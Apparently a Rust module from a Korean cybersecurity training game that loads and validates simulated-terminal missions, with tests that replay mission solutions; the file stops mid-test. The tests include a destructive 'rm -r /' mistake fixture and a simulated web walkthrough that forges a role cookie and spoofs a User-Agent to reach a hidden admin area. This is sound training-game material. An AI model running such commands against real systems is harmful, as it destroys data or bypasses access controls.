//! 미션 콘텐츠: `missions/tracks.yaml` + `missions/<트랙>/<미션 id>.yaml`(미션당 파일 하나)
//! 그리고 보스 공통 실패 멘트 `missions/fail-lines.yaml`.
//! 미션에는 실행할 코드가 없고, 채점은 `core-lab-engine`의 `Check`만 쓴다 (ADR 0004).
use crate::{ContentError, FILES, check_id, check_text, err, load, yaml};
use core_lab_engine::{
    Check, FileDef, GoalDef, GroupDef, LabDef, LabSession, Limits, NetDef, RouteDef, SqliteDef,
    UserDef,
};
use serde::{Deserialize, Serialize};
use std::collections::HashSet;

#[derive(Debug)]
pub struct Track {
    pub id: String,
    pub title: String,
    pub description: String,
    /// `order` 순, 보스가 맨 뒤. 비어 있으면 "준비 중".
    pub missions: Vec<Mission>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Mission {
    /// 파일 이름에서 온다.
    #[serde(skip)]
    pub id: String,
    pub title: String,
    order: u32,
    /// 보스: 일반 미션을 모두 끝내야 열린다. 힌트 없이 "확인"으로 채점한다.
    // shortcut: 이름은 예전 확인 미션의 것. 화면 컴포넌트를 다음에 고칠 때 `boss`로 바꾼다.
    #[serde(default)]
    pub placement: bool,
    /// 보스 전용 실패 멘트.
    #[serde(default)]
    pub fail_lines: Vec<String>,
    /// 보스: 이 파일들의 처음 내용이 어느 파일에도 남지 않으면 게임오버.
    #[serde(default)]
    keep: Vec<String>,
    pub minutes: u32,
    /// HoodMan 브리핑 1~3줄.
    pub briefing: String,
    user: String,
    cwd: String,
    #[serde(default)]
    groups: Vec<GroupDef>,
    #[serde(default)]
    users: Vec<UserDef>,
    #[serde(default)]
    files: Vec<FileDef>,
    /// 흉내 낸 웹 서버의 응답표 (Web 트랙).
    #[serde(default)]
    http: Vec<RouteDef>,
    /// 흉내 낸 `sqlite3`의 DB (SQL 트랙).
    #[serde(default)]
    sqlite: Option<SqliteDef>,
    /// 흉내 낸 내부망과 `ip`·`ping`·`nc`·`ss`·`nmap` (Network 트랙).
    #[serde(default)]
    net: Option<NetDef>,
    pub goals: Vec<MissionGoal>,
    #[serde(default)]
    mistakes: Vec<Mistake>,
    /// 진행이 막혔을 때 힌트를 권하는 대사. 보스는 없다.
    #[serde(default)]
    pub nudge: String,
    pub success: Success,
    pub cards: Vec<Card>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct MissionGoal {
    pub id: String,
    pub text: String,
    check: Check,
    /// 보스는 없다.
    pub hint: Option<Hint>,
    /// 이 목표를 깨는 데 꼭 필요한 `files` 경로. 보스는 없다.
    #[serde(default)]
    required_files: Vec<String>,
}

/// 힌트 3단계: 방향 → 명령 이름 → 정답 명령.
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Hint {
    pub direction: String,
    pub command: String,
    pub answer: Vec<String>,
}

/// 흔한 실수: 첫 낱말이 `command`이고(`arg`가 있으면 같은 인자가 있을 때) `line`을 말한다. 대소문자를 가린다.
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct Mistake {
    command: String,
    arg: Option<String>,
    line: String,
    /// 있으면 화면에 이 글이 나왔을 때만 말한다. 맞는 명령에는 조용하게.
    shows: Option<String>,
    /// 이 옵션 가운데 하나라도 있으면 말하지 않는다.
    #[serde(default)]
    without: Vec<String>,
    /// 실수가 아니라, 이 명령으로 목표를 깼을 때 건네는 한마디.
    #[serde(default)]
    cleared: bool,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Success {
    pub line: String,
    /// 정답을 보고 끝냈을 때의 대사. 보스는 없다.
    #[serde(default)]
    pub assisted: String,
    /// "방금 한 일과 왜 됐는지" 세 줄.
    pub explain: Vec<String>,
}

#[derive(Debug, Clone, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct Card {
    pub id: String,
    pub title: String,
    pub body: String,
    /// 도감 카드에 보이는 대표 명령 한 줄.
    pub command: String,
    /// 조각 그림: 명령이나 로그 한 줄을 나눈 것.
    pub figure: Vec<Piece>,
    /// 파일에는 레슨 id를 적고, 로드할 때 그 레슨 본문으로 바꾼다("더 보기").
    #[serde(default)]
    pub more: Option<String>,
}

/// 조각 하나: 글자와 그 뜻. `accent`는 그림마다 하나.
#[derive(Debug, Clone, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct Piece {
    pub text: String,
    pub label: String,
    #[serde(default)]
    pub accent: bool,
}

impl Mission {
    /// 미션의 환경·목표 부분. `core-lab-env`가 그대로 돌린다.
    pub fn lab_def(&self) -> LabDef {
        LabDef {
            id: self.id.clone(),
            title: self.title.clone(),
            summary: self.briefing.clone(),
            order: self.order,
            minutes: self.minutes,
            intro: self.briefing.clone(),
            user: self.user.clone(),
            cwd: self.cwd.clone(),
            groups: self.groups.clone(),
            users: self.users.clone(),
            files: self.files.clone(),
            goals: self
                .goals
                .iter()
                .map(|g| GoalDef {
                    id: g.id.clone(),
                    text: g.text.clone(),
                    check: g.check.clone(),
                })
                .collect(),
            hints: Vec::new(),
            web: None,
            http: self.http.clone(),
            sqlite: self.sqlite.clone(),
            net: self.net.clone(),
        }
    }

    /// 게임오버 판정에 쓰는, 하나라도 사라지면 안 되는 글.
    pub fn kept_texts(&self) -> impl Iterator<Item = &str> {
        self.keep.iter().filter_map(|path| {
            let file = self.files.iter().find(|f| f.path == *path)?;
            Some(file.content.as_str())
        })
    }

    /// 목표에 꼭 필요한 파일의 (경로, 처음 내용).
    pub fn required<'a>(
        &'a self,
        goal: &'a MissionGoal,
    ) -> impl Iterator<Item = (&'a str, &'a str)> {
        goal.required_files.iter().filter_map(|path| {
            let file = self.files.iter().find(|f| f.path == *path)?;
            Some((file.path.as_str(), file.content.as_str()))
        })
    }

    /// HoodMan이 이 미션에서 하는 말. 일반 미션의 briefing은 미션 설명이라 뺀다.
    pub fn spoken(&self) -> impl Iterator<Item = &str> {
        [
            self.placement.then_some(&self.briefing),
            Some(&self.nudge),
            Some(&self.success.line),
            Some(&self.success.assisted),
        ]
        .into_iter()
        .flatten()
        .chain(&self.fail_lines)
        .chain(self.mistakes.iter().map(|m| &m.line))
        .map(String::as_str)
        .filter(|l| !l.is_empty())
    }

    /// 입력한 줄이 미리 정해 둔 흔한 실수면 그 대사.
    pub fn mistake(&self, line: &str, progressed: bool, screen: &str) -> Option<&str> {
        // `Downloads/`와 `Downloads`는 같게 보되 `/`는 그대로 둔다.
        fn trim(a: &str) -> &str {
            match a.trim_end_matches('/') {
                "" => a,
                t => t,
            }
        }
        let mut words = line.split_whitespace().peekable();
        // `sudo 명령`도 뒤 명령의 실수로 본다. `sudo` 자체를 정한 미션은 그대로다.
        if !self.mistakes.iter().any(|m| m.command == "sudo") {
            words.next_if_eq(&"sudo");
        }
        let command = words.next()?;
        let args: Vec<&str> = words.map(trim).collect();
        // 한 글자 옵션은 `-ib`처럼 묶어 써도 같다.
        let has = |flag: &str| {
            args.iter().any(|a| match flag.strip_prefix('-') {
                Some(c) if c.len() == 1 => {
                    a.starts_with('-') && !a.starts_with("--") && a.contains(c)
                }
                _ => *a == flag,
            })
        };
        self.mistakes
            .iter()
            .find(|m| {
                m.cleared == progressed
                    && m.command == command
                    && m.arg.as_deref().is_none_or(|a| args.contains(&trim(a)))
                    && m.shows.as_deref().is_none_or(|s| screen.contains(s))
                    && !m.without.iter().any(|flag| has(flag))
            })
            .map(|m| m.line.as_str())
    }

    fn validate(&self, file: &str) -> Result<(), ContentError> {
        check_id(file, &self.id)?;
        check_text(file, "title", &self.title)?;
        check_text(file, "briefing", &self.briefing)?;
        if self.briefing.trim().lines().count() > 3 {
            return Err(err(file, "briefing은 3줄 이하여야 합니다"));
        }
        let goals = if self.placement { 6..=8 } else { 2..=4 };
        if !goals.contains(&self.goals.len()) {
            return Err(err(file, format!("목표는 {goals:?}개여야 합니다")));
        }
        for g in &self.goals {
            if self.required(g).count() != g.required_files.len()
                || (self.placement && !g.required_files.is_empty())
            {
                return Err(err(
                    file,
                    "required_files는 일반 미션의 files에 있는 경로여야 합니다",
                ));
            }
            match &g.hint {
                Some(h) if !self.placement => {
                    check_text(file, "hint.direction", &h.direction)?;
                    check_text(file, "hint.command", &h.command)?;
                    check_text(file, "hint.answer", &h.answer.join("\n"))?;
                }
                None if self.placement => {}
                _ => return Err(err(file, "힌트는 일반 미션에만, 모든 목표에 있어야 합니다")),
            }
        }
        if self.placement {
            if self.fail_lines.is_empty() || !self.mistakes.is_empty() {
                return Err(err(
                    file,
                    "보스는 fail_lines가 있고 mistakes가 없어야 합니다",
                ));
            }
            for line in &self.fail_lines {
                check_text(file, "fail_lines", line)?;
            }
            if self.keep.is_empty() || self.kept_texts().count() != self.keep.len() {
                return Err(err(file, "keep은 files에 있는 경로여야 합니다"));
            }
        } else {
            if !self.fail_lines.is_empty() || !self.keep.is_empty() {
                return Err(err(file, "fail_lines와 keep은 보스에만 씁니다"));
            }
            check_text(file, "nudge", &self.nudge)?;
            check_text(file, "success.assisted", &self.success.assisted)?;
        }
        for m in &self.mistakes {
            check_text(file, "mistakes.command", &m.command)?;
            check_text(file, "mistakes.line", &m.line)?;
        }
        check_text(file, "success.line", &self.success.line)?;
        if self.success.explain.len() != 3 {
            return Err(err(file, "success.explain은 3줄이어야 합니다"));
        }
        if !(1..=2).contains(&self.cards.len()) {
            return Err(err(file, "개념 카드는 1~2장이어야 합니다"));
        }
        LabSession::new(&self.lab_def(), Limits::default())
            .map_err(|e| err(file, e.to_string()))?;
        Ok(())
    }
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct TrackMeta {
    id: String,
    title: String,
    description: String,
}

const TRACKS: &str = "missions/tracks.yaml";
const FAIL_LINES: &str = "missions/fail-lines.yaml";

pub fn bundled_fail_lines() -> Result<Vec<String>, ContentError> {
    let text = FILES
        .iter()
        .find(|(file, _)| *file == FAIL_LINES)
        .ok_or_else(|| err(FAIL_LINES, "파일이 없습니다"))?
        .1;
    yaml(FAIL_LINES, text)
}

pub fn bundled_tracks() -> Result<Vec<Track>, ContentError> {
    load_tracks(FILES)
}

pub fn load_tracks(files: &[(&str, &str)]) -> Result<Vec<Track>, ContentError> {
    let lessons: Vec<_> = load(files)?.into_iter().flat_map(|c| c.lessons).collect();
    let text = files
        .iter()
        .find(|(file, _)| *file == TRACKS)
        .ok_or_else(|| err(TRACKS, "파일이 없습니다"))?
        .1;
    let metas: Vec<TrackMeta> = yaml(TRACKS, text)?;
    let mut tracks: Vec<Track> = Vec::new();
    for meta in metas {
        check_id(TRACKS, &meta.id)?;
        check_text(TRACKS, "title", &meta.title)?;
        check_text(TRACKS, "description", &meta.description)?;
        if tracks.iter().any(|t| t.id == meta.id) {
            return Err(err(TRACKS, format!("중복된 트랙 id: {}", meta.id)));
        }
        tracks.push(Track {
            id: meta.id,
            title: meta.title,
            description: meta.description,
            missions: Vec::new(),
        });
    }

    let (mut ids, mut card_ids) = (HashSet::new(), HashSet::new());
    for &(file, text) in files {
        let Some(rest) = file
            .strip_prefix("missions/")
            .filter(|_| file != TRACKS && file != FAIL_LINES)
        else {
            continue;
        };
        let (track, id) = rest
            .strip_suffix(".yaml")
            .and_then(|r| r.split_once('/'))
            .filter(|(_, id)| !id.contains('/'))
            .ok_or_else(|| err(file, "missions/<트랙>/<id>.yaml 형식이 아닙니다"))?;
        let track = tracks
            .iter_mut()
            .find(|t| t.id == track)
            .ok_or_else(|| err(file, "tracks.yaml에 없는 트랙입니다"))?;
        let mut mission: Mission = yaml(file, text)?;
        mission.id = id.to_string();
        mission.validate(file)?;
        if !ids.insert(mission.id.clone()) {
            return Err(err(file, format!("중복된 미션 id: {id}")));
        }
        for card in &mut mission.cards {
            check_id(file, &card.id)?;
            check_text(file, "cards.title", &card.title)?;
            check_text(file, "cards.body", &card.body)?;
            check_text(file, "cards.command", &card.command)?;
            if card.command.trim().contains('\n') {
                return Err(err(file, "cards.command는 한 줄이어야 합니다"));
            }
            if !(2..=6).contains(&card.figure.len()) {
                return Err(err(file, "cards.figure는 2~6조각이어야 합니다"));
            }
            for piece in &card.figure {
                check_text(file, "cards.figure.text", &piece.text)?;
                check_text(file, "cards.figure.label", &piece.label)?;
            }
            if card.figure.iter().filter(|p| p.accent).count() != 1 {
                return Err(err(file, "cards.figure의 강조는 하나여야 합니다"));
            }
            if !card_ids.insert(card.id.clone()) {
                return Err(err(file, format!("중복된 카드 id: {}", card.id)));
            }
            if let Some(lesson) = card.more.take() {
                let body = lessons.iter().find(|l| l.id == lesson).map(|l| &l.body);
                card.more = Some(
                    body.ok_or_else(|| err(file, format!("없는 레슨입니다: {lesson}")))?
                        .clone(),
                );
            }
        }
        if track
            .missions
            .iter()
            .any(|m| (m.placement && mission.placement) || m.order == mission.order)
        {
            return Err(err(file, "order나 보스가 겹칩니다"));
        }
        track.missions.push(mission);
    }
    for track in &mut tracks {
        track.missions.sort_by_key(|m| (m.placement, m.order));
    }
    Ok(tracks)
}

#[cfg(test)]
mod tests {
    use super::*;
    use core_lab_engine::Session;

    const LIST: (&str, &str) = (
        TRACKS,
        "- { id: t, title: 트랙, description: 설명 }\n- { id: later, title: 나중, description: 설명 }\n",
    );
    const MISSION: &str = r#"
title: 미션
order: 1
minutes: 5
briefing: 해 봐라
user: s
cwd: /home/s
groups: [{ name: s, gid: 1000 }]
users: [{ name: s, uid: 1000, gid: 1000 }]
files: [{ path: /home/s, dir: true }]
goals:
  - { id: a, text: A, check: { type: ran, command: ls }, hint: { direction: d, command: c, answer: [ls] } }
  - { id: b, text: B, check: { type: ran, command: pwd }, hint: { direction: d, command: c, answer: [pwd] } }
mistakes:
  - { command: cd, arg: downloads, line: 대문자 }
  - { command: sl, line: 오타 }
  - { command: rm, arg: /, line: 뿌리 }
nudge: n
success: { line: l, assisted: a, explain: [x, y, z] }
cards: [{ id: card, title: 카드, body: 본문, command: ls, figure: [{ text: ls, label: 목록, accent: true }, { text: -a, label: 전부 }] }]
"#;

    fn mission(text: &str) -> Result<Vec<Track>, ContentError> {
        load_tracks(&[LIST, ("missions/t/m.yaml", text)])
    }

    #[test]
    fn loads_missions_into_tracks() {
        let tracks = mission(MISSION).unwrap();
        assert_eq!(tracks.len(), 2);
        assert_eq!(tracks[0].missions[0].id, "m");
        assert!(tracks[1].missions.is_empty());
    }

    #[test]
    fn mistakes_match_whole_words_and_case() {
        let tracks = mission(MISSION).unwrap();
        let m = &tracks[0].missions[0];
        assert_eq!(m.mistake("cd downloads", false, ""), Some("대문자"));
        assert_eq!(m.mistake("  cd   downloads/ ", false, ""), Some("대문자"));
        assert_eq!(m.mistake("sl -a", false, ""), Some("오타"));
        assert_eq!(m.mistake("rm -r /", false, ""), Some("뿌리"));
        for ok in ["cd Downloads", "cd downloads2", "ls", "", "rm -r /tmp"] {
            assert_eq!(m.mistake(ok, false, ""), None, "{ok}");
        }
    }

    #[test]
    fn bad_missions_name_the_file() {
        let cases = [
            MISSION.replace("order: 1", "order: 1\nrun: rm"),
            MISSION.replace("briefing: 해 봐라", "briefing: \"1\\n2\\n3\\n4\""),
            MISSION.replace("explain: [x, y, z]", "explain: [x]"),
            MISSION.replace("answer: [ls]", "answer: []"),
            MISSION.replace("type: ran, command: ls", "type: shell"),
            MISSION.replace("user: s\n", "user: nobody\n"),
            MISSION.replace("body: 본문", "body: 본문, more: no-lesson"),
            MISSION.replace("  - { id: b,", "  # { id: b,"),
            MISSION.replace("command: ls, figure", "command: \"\", figure"),
            MISSION.replace("label: 전부", "label: \" \""),
            MISSION.replace(", { text: -a, label: 전부 }", ""),
            MISSION.replace(", accent: true", ""),
            MISSION.replace("label: 전부", "label: 전부, accent: true"),
        ];
        for text in &cases {
            let e = mission(text).unwrap_err();
            assert_eq!(e.file, "missions/t/m.yaml", "{}", e.reason);
        }
        assert_eq!(
            load_tracks(&[LIST, ("missions/zz/m.yaml", MISSION)])
                .unwrap_err()
                .file,
            "missions/zz/m.yaml"
        );
    }

    const NET: &str = "net: { iface: { name: eth0, addr: 10.20.0.5/24 }, hosts: [{ name: files, addr: 10.20.0.12, ports: [{ port: 4444, service: files-agent, version: HoodFiles 1.2, banner: ready, talk: [{ on: HELLO, reply: HI }] }] }, { name: hidden, addr: 10.20.0.30, in_hosts: false, ports: [{ port: 8080, service: http }] }], listen: [{ port: 22, process: sshd, pid: 744 }] }\n";

    /// `net:` 블록은 /etc/hosts를 만들고, 기존 `ran`·`file_text` 채점으로 풀이를 확인할 수 있다.
    #[test]
    fn net_block_builds_the_lab_and_is_gradable() {
        let text = MISSION
            .replace("goals:\n", &format!("{NET}goals:\n"))
            .replace("type: ran, command: ls", "type: all, checks: [{ type: ran, command: echo, arg: HELLO }, { type: ran, command: nc, arg: \"files 4444\" }]")
            .replace("type: ran, command: pwd", "type: ran, command: nmap, arg: -p-");
        let tracks = mission(&text).unwrap();
        let mut s = session(&tracks[0].missions[0]);
        assert_eq!(
            s.run("cat /etc/hosts").text,
            "127.0.0.1\tlocalhost\n10.20.0.5\thoodlab\n10.20.0.12\tfiles\n"
        );
        assert!(
            s.run("echo HELLO | nc files 4444")
                .text
                .contains("ready\nHI\n")
        );
        assert_eq!(s.goals(), [true, false]);
        assert!(
            s.run("nmap -p- -sV 10.20.0.30")
                .text
                .contains("8080/tcp open  http")
        );
        assert!(s.run("ss -tlnp").text.contains("sshd"));
        assert_eq!(s.goals(), [true, true]);
        // 결과를 파일로 남기는 풀이는 file_text로 채점한다.
        let text = text.replace(
            "type: ran, command: nmap, arg: -p-",
            "type: file_text, path: /home/s/h.txt, equals: \"10.20.0.12 files\"",
        );
        let tracks = mission(&text).unwrap();
        let mut s = session(&tracks[0].missions[0]);
        s.run("getent hosts files > h.txt");
        assert_eq!(s.goals(), [false, true]);
    }

    #[test]
    fn net_block_is_validated() {
        for (from, to) in [
            ("addr: 10.20.0.5/24", "addr: 10.20.0.5"),
            ("addr: 10.20.0.12", "addr: 10.20.0.5"),
            ("name: files,", "name: files, color: red,"),
            ("pid: 744", "pid: 744, fd: 3"),
            ("port: 4444", "port: 0"),
            ("service: http", "service: ''"),
        ] {
            let text = MISSION.replace("goals:\n", &format!("{}goals:\n", NET.replace(from, to)));
            assert_eq!(
                mission(&text).unwrap_err().file,
                "missions/t/m.yaml",
                "{from}"
            );
        }
    }

    fn session(m: &Mission) -> Session {
        Session::new(&m.lab_def(), Limits::default()).unwrap()
    }

    #[test]
    fn bundled_terminal_track_shape() {
        let tracks = bundled_tracks().unwrap();
        let ids: Vec<_> = tracks.iter().map(|t| t.id.as_str()).collect();
        assert_eq!(
            ids,
            [
                "terminal", "logs", "network", "web", "sqli", "crypto", "auth", "server",
                "foothold"
            ]
        );
        let terminal = &tracks[0].missions;
        assert_eq!(terminal.len(), 10);
        let (boss, stages) = terminal.split_last().unwrap();
        assert!(boss.placement);
        assert!(stages.iter().all(|m| !m.placement));
        assert_eq!(stages[0].id, "terminal-first-steps");
        assert_eq!(stages[6].id, "terminal-pipes");
        assert_eq!(boss.id, "terminal-hoodinal");
        assert_eq!(boss.fail_lines.len(), 5);
        let lines: HashSet<_> = bundled_fail_lines()
            .unwrap()
            .into_iter()
            .chain(boss.fail_lines.clone())
            .collect();
        assert_eq!(lines.len(), 55, "실패 멘트는 겹치지 않아야 한다");
        let logs = &tracks[1].missions;
        assert_eq!(logs.len(), 11);
        let (log_boss, log_stages) = logs.split_last().unwrap();
        assert!(log_stages.iter().all(|m| !m.placement));
        assert_eq!(log_boss.id, "log-hoodlog");
        assert_eq!(log_boss.fail_lines.len(), 5);
        let lines: HashSet<_> = lines
            .into_iter()
            .chain(log_boss.fail_lines.clone())
            .collect();
        assert_eq!(lines.len(), 60, "실패 멘트는 겹치지 않아야 한다");
        let net = &tracks[2].missions;
        assert_eq!(net.len(), 11);
        let (net_boss, net_stages) = net.split_last().unwrap();
        assert!(net_stages.iter().all(|m| !m.placement));
        assert_eq!(net_boss.id, "net-nethood");
        assert_eq!(net_boss.fail_lines.len(), 51);
        let lines: HashSet<_> = lines
            .into_iter()
            .chain(net_boss.fail_lines.clone())
            .collect();
        assert_eq!(lines.len(), 111, "실패 멘트는 겹치지 않아야 한다");
        let web = &tracks[3].missions;
        assert_eq!(web.len(), 11);
        let (web_boss, web_stages) = web.split_last().unwrap();
        assert!(web_stages.iter().all(|m| !m.placement));
        assert_eq!(web_boss.id, "web-webhood");
        assert_eq!(web_boss.fail_lines.len(), 5);
        let lines: HashSet<_> = lines
            .into_iter()
            .chain(web_boss.fail_lines.clone())
            .collect();
        assert_eq!(lines.len(), 116, "실패 멘트는 겹치지 않아야 한다");
        let sql = &tracks[4].missions;
        assert_eq!(sql.len(), 9);
        let (sql_boss, sql_stages) = sql.split_last().unwrap();
        assert!(sql_stages.iter().all(|m| !m.placement));
        assert_eq!(sql_boss.id, "sql-sqhood");
        assert_eq!(sql_boss.fail_lines.len(), 5);
        let lines: HashSet<_> = lines
            .into_iter()
            .chain(sql_boss.fail_lines.clone())
            .collect();
        assert_eq!(lines.len(), 121, "실패 멘트는 겹치지 않아야 한다");
        let mut lines = lines;
        for (track, len, boss_id) in [
            (5, 5, "crypto-crypthood"),
            (6, 5, "auth-authood"),
            (7, 4, "server-boss"),
            (8, 5, "foothold-boss"),
        ] {
            let missions = &tracks[track].missions;
            assert_eq!(missions.len(), len);
            let (boss, stages) = missions.split_last().unwrap();
            assert!(stages.iter().all(|m| !m.placement));
            assert_eq!(boss.id, boss_id);
            assert_eq!(boss.fail_lines.len(), 5);
            lines.extend(boss.fail_lines.clone());
        }
        assert_eq!(lines.len(), 141, "실패 멘트는 겹치지 않아야 한다");
        assert_eq!(tracks.iter().map(|t| t.missions.len()).sum::<usize>(), 71);
        assert!(
            terminal
                .iter()
                .any(|m| m.cards.iter().any(|c| c.more.is_some()))
        );
    }

    #[test]
    fn every_bundled_card_has_a_figure() {
        let tracks = bundled_tracks().unwrap();
        let cards: Vec<_> = tracks
            .iter()
            .flat_map(|t| &t.missions)
            .flat_map(|m| &m.cards)
            .collect();
        assert_eq!(cards.len(), 78);
        assert!(cards.iter().all(|c| c.figure.len() >= 2));
    }

    /// 도감은 긴 본문을 바로 펼치므로, 두 카드가 같은 본문을 쓰면 한쪽은 주제와 어긋난다.
    #[test]
    fn bundled_cards_do_not_share_long_bodies() {
        let tracks = bundled_tracks().unwrap();
        let mut seen = HashSet::new();
        for card in tracks
            .iter()
            .flat_map(|t| &t.missions)
            .flat_map(|m| &m.cards)
        {
            if let Some(body) = &card.more {
                assert!(seen.insert(body), "{}: 다른 카드와 같은 본문", card.id);
            }
        }
    }

    /// 정답 힌트를 차례로 치면 모든 번들 미션이 끝나고, 시작하자마자 달성되는 목표는 없다.
    #[test]
    fn every_bundled_mission_is_solved_by_its_answers() {
        let tracks = bundled_tracks().unwrap();
        for m in tracks
            .iter()
            .flat_map(|t| &t.missions)
            .filter(|m| !m.placement)
        {
            let mut s = session(m);
            s.run("help");
            assert!(s.goals().iter().all(|g| !g), "{}: 시작부터 달성", m.id);
            for (i, goal) in m.goals.iter().enumerate() {
                for line in &goal.hint.as_ref().unwrap().answer {
                    // 터미널은 한글 입력을 받지 않는다.
                    assert!(line.is_ascii(), "{}: {line}", m.id);
                    s.run(line);
                }
                assert!(
                    s.goals()[i],
                    "{}: {} 정답이 목표를 달성하지 않음",
                    m.id,
                    goal.id
                );
            }
            assert!(s.is_complete(), "{}", m.id);
        }
    }

    /// `sudo`를 붙여 친 정답도 같게 채점한다. 셸 내장 명령은 실제처럼 sudo로 부를 수 없다.
    #[test]
    fn every_bundled_mission_is_solved_with_sudo() {
        let tracks = bundled_tracks().unwrap();
        for m in tracks
            .iter()
            .flat_map(|t| &t.missions)
            .filter(|m| !m.placement)
        {
            let (mut plain, mut sudo) = (session(m), session(m));
            for line in m
                .goals
                .iter()
                .flat_map(|g| &g.hint.as_ref().unwrap().answer)
            {
                let builtin = [
                    "cd ", "export ", "history", "help", "type ", "unset ", "alias ",
                ]
                .iter()
                .any(|b| line.starts_with(b))
                    || line == "cd";
                // `for`·`if`·대입 앞에는 실제로도 sudo를 붙일 수 없다.
                let syntax = ["for ", "while ", "if "]
                    .iter()
                    .any(|k| line.starts_with(k))
                    || line
                        .split_whitespace()
                        .next()
                        .is_some_and(|w| w.contains('='));
                let typed = if builtin || syntax {
                    line.clone()
                } else {
                    format!("sudo {line}")
                };
                let (want, got) = (plain.run(line), sudo.run(&typed));
                assert_eq!(got.failed, want.failed, "{}: {typed}\n{}", m.id, got.text);
                // `history`는 친 줄 그대로를 보여 준다.
                if !line.contains("history") {
                    assert_eq!(got.text, want.text, "{}: {typed}", m.id);
                }
                assert_eq!(sudo.goals(), plain.goals(), "{}: {typed}", m.id);
            }
            assert!(sudo.is_complete(), "{}", m.id);
        }
    }

    /// 보스를 처음부터 끝까지 푼다. 중간에 지켜야 할 파일을 잃지 않는다.
    #[test]
    fn hoodinal_can_be_solved() {
        let tracks = bundled_tracks().unwrap();
        let boss = tracks[0].missions.last().unwrap();
        let mut s = session(boss);
        assert!(s.goals_now().iter().all(|g| !g));
        for line in [
            "ls -a /srv/site/uploads",
            "ls -l /srv/site",
            "ls -a /tmp",
            "grep sync /srv/site/logs/access.log",
            "mkdir evidence",
            "cp /srv/site/logs/access.log evidence/",
            "mv /srv/site/uploads/.sync.sh evidence/",
            "chmod 600 evidence/.sync.sh",
            "echo 203.0.113.66 > evidence/report.txt",
            "grep 203.0.113.66 evidence/access.log | wc -l >> evidence/report.txt",
            "chmod 644 /srv/site/index.html /srv/site/menu.txt",
            "chmod 600 /srv/site/config.env",
            "rm -r /tmp/.x11-cache",
        ] {
            assert!(!s.run(line).failed, "{line}");
            assert!(boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
        assert_eq!(s.goals_now(), [true; 7]);
        // 되돌리면 "지금" 판정은 미달이다.
        s.run("chmod 666 /srv/site/menu.txt");
        assert!(!s.goals_now()[4]);
    }

    #[test]
    fn hoodinal_losing_kept_files_is_detected() {
        let tracks = bundled_tracks().unwrap();
        let boss = tracks[0].missions.last().unwrap();
        for line in [
            "rm /srv/site/logs/access.log",
            "echo x > /srv/site/index.html",
            "rm -r /srv/site/uploads",
            "mv /srv/site/menu.txt /srv/site/config.env",
        ] {
            let mut s = session(boss);
            s.run(line);
            assert!(!boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
    }

    #[test]
    fn hoodlog_can_be_solved_and_the_noisy_ip_is_a_decoy() {
        let tracks = bundled_tracks().unwrap();
        let boss = tracks[1].missions.last().unwrap();
        let mut s = session(boss);
        assert!(s.goals_now().iter().all(|g| !g));
        // 실패 1위를 침입자로 적으면 틀린다.
        s.run("echo 203.0.113.140 > report/intruder.txt");
        assert!(!s.goals_now()[1]);
        for line in [
            "grep Failed incident/auth.log | grep 203.0.113.140 | wc -l",
            "echo 203.0.113.140 > report/noisy.txt",
            "grep Accepted incident/auth.log",
            "echo 198.51.100.87 > report/intruder.txt",
            "echo deploy > report/account.txt",
            "echo 03:41:07 > report/time.txt",
            "grep 198.51.100.87 incident/access.log > report/web.txt",
            "echo /backup/site-full.tar.gz > report/stolen.txt",
            "chmod 600 report/intruder.txt",
        ] {
            assert!(!s.run(line).failed, "{line}");
            assert!(boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
        assert_eq!(s.goals_now(), [true; 7]);
        for line in [
            "rm incident/auth.log",
            "echo x > incident/access.log",
            "rm -r incident",
        ] {
            let mut s = session(boss);
            s.run(line);
            assert!(!boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
    }

    #[test]
    fn webhood_can_be_solved_and_the_admin_comment_is_a_decoy() {
        let tracks = bundled_tracks().unwrap();
        let boss = tracks[3].missions.last().unwrap();
        let mut s = session(boss);
        assert!(s.goals_now().iter().all(|g| !g));
        assert!(s.run("curl webhood.lab/admin").text.contains("후훗"));
        // 잡힌 요청의 User-Agent 없이는 뒷방이 열리지 않는다.
        assert!(s.run("curl webhood.lab/spider-den").text.contains("닫혀"));
        let agent = "-H 'User-Agent: EightLegs/8.0'";
        let keeper = "-b 'den=a81f3c; role=keeper'";
        assert!(
            s.run(&format!(
                "curl {agent} -b 'den=a81f3c; role=guest' webhood.lab/spider-den/ledger"
            ))
            .text
            .contains("keeper")
        );
        for line in [
            "cat case/letter.txt case/capture.txt".to_string(),
            "curl webhood.lab/robots.txt".into(),
            "curl -i webhood.lab/attic".into(),
            "echo /spider-den > report/path.txt".into(),
            "curl -I webhood.lab".into(),
            "echo webd/0.9.1 > report/server.txt".into(),
            format!("curl {agent} webhood.lab/spider-den"),
            format!(
                "curl -i {agent} -d 'id=weaver&pw=silk-road-88&gate=silk-gate' webhood.lab/spider-den/login"
            ),
            "echo a81f3c > report/den.txt".into(),
            format!("curl {agent} {keeper} webhood.lab/spider-den/ledger"),
            format!(
                "curl {agent} {keeper} 'webhood.lab/spider-den/order?id=1337' > report/order.txt"
            ),
            "echo 198.51.100.87 > report/ip.txt".into(),
            format!("curl -i {agent} {keeper} 'webhood.lab/spider-den/order?id=1337' | grep Query"),
            "echo shipments > report/table.txt".into(),
            "chmod 600 report/den.txt".into(),
        ] {
            assert!(!s.run(&line).failed, "{line}");
            assert!(boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
        assert_eq!(s.goals_now(), [true; 7]);
        for line in [
            "rm case/letter.txt",
            "curl webhood.lab > case/capture.txt",
            "rm -r case",
        ] {
            let mut s = session(boss);
            s.run(line);
            assert!(!boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
    }

    /// 도움말·사용법의 예시 대역은 미션의 실제 대역이어야 한다(복사해 치면 그대로 된다).
    #[test]
    fn network_help_examples_use_the_mission_subnet() {
        let tracks = bundled_tracks().unwrap();
        for m in &tracks[2].missions {
